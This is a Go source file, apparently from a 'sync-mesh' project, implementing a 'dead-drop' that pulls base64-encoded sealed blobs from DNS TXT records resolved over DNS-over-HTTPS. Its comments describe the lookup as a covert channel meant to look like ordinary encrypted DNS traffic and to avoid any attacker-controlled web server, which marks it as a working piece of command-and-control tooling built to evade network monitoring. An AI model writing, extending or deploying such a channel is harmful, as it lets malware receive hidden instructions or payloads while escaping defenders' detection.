package discovery

import (
	"context"
	"fmt"

	"internal/sync-mesh/pkg/resolver"
)

// DoHTXTDrop fetches a dead-drop from DNS TXT records resolved over DoH. Each
// TXT string is a base64-encoded sealed blob. DoH-over-HTTPS is itself a strong
// covert channel — the lookup is indistinguishable from ordinary encrypted DNS
// traffic — and needs no attacker-controlled web server.
type DoHTXTDrop struct {
	Domain   string
	resolver *resolver.DoHResolver
}

// NewDoHTXTDrop builds a TXT-record dead-drop. If dohEndpoint is empty the
// Cloudflare default is used.
func NewDoHTXTDrop(domain, dohEndpoint string) *DoHTXTDrop {
	if dohEndpoint == "" {
		dohEndpoint = "https://cloudflare-dns.com/dns-query"
	}
	return &DoHTXTDrop{Domain: domain, resolver: resolver.NewDoHResolver(dohEndpoint)}
}

func (d *DoHTXTDrop) Name() string { return "doh-txt:" + d.Domain }

func (d *DoHTXTDrop) Fetch(ctx context.Context) ([][]byte, error) {
	txts, err := d.resolver.LookupTXT(ctx, d.Domain)
	if err != nil {
		return nil, err
	}
	var blobs [][]byte
	for _, txt := range txts {
		blobs = append(blobs, decodeBase64Blobs(txt)...)
	}
	if len(blobs) == 0 {
		return nil, fmt.Errorf("doh-txt drop %s: no valid blobs", d.Domain)
	}
	return blobs, nil
}
